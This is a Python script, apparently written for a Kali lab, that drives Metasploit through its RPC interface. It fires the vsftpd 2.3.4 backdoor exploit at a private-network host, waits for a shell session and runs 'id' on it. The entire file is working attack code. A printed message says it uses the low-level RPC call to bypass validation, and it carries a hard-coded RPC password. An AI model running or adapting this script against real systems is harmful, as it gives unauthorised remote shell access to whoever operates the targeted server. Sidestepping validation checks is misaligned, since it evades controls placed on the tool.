import sys, time
sys.path.insert(0, "/home/kali/rl-lab-reel")
from pymetasploit3.msfrpc import MsfRpcClient

TARGET = "192.168.56.11"
c = MsfRpcClient("labpass123", port=55553, ssl=True)

before = set(c.sessions.list.keys())
print(">>> module.execute RPC bas-niveau (bypass validation)...")
res = c.call("module.execute", ["exploit", "unix/ftp/vsftpd_234_backdoor",
             {"RHOSTS": TARGET, "PAYLOAD": "cmd/unix/interact"}])
print("res:", res)

sid_found = None
for i in range(25):
    time.sleep(1)
    new = set(c.sessions.list.keys()) - before
    if new:
        sid_found = list(new)[0]
        break
print(">>> session trouvee apres", i+1, "s :", sid_found)

if sid_found is not None:
    info = c.sessions.list[sid_found]
    print("info session:", {k: info.get(k) for k in ("type","session_host","target_host","tunnel_peer","info")})
    sess = c.sessions.session(sid_found)
    sess.write("id" + chr(10))
    time.sleep(2)
    print("SORTIE id:", repr(sess.read()))
else:
    print("ECHEC: aucune session")
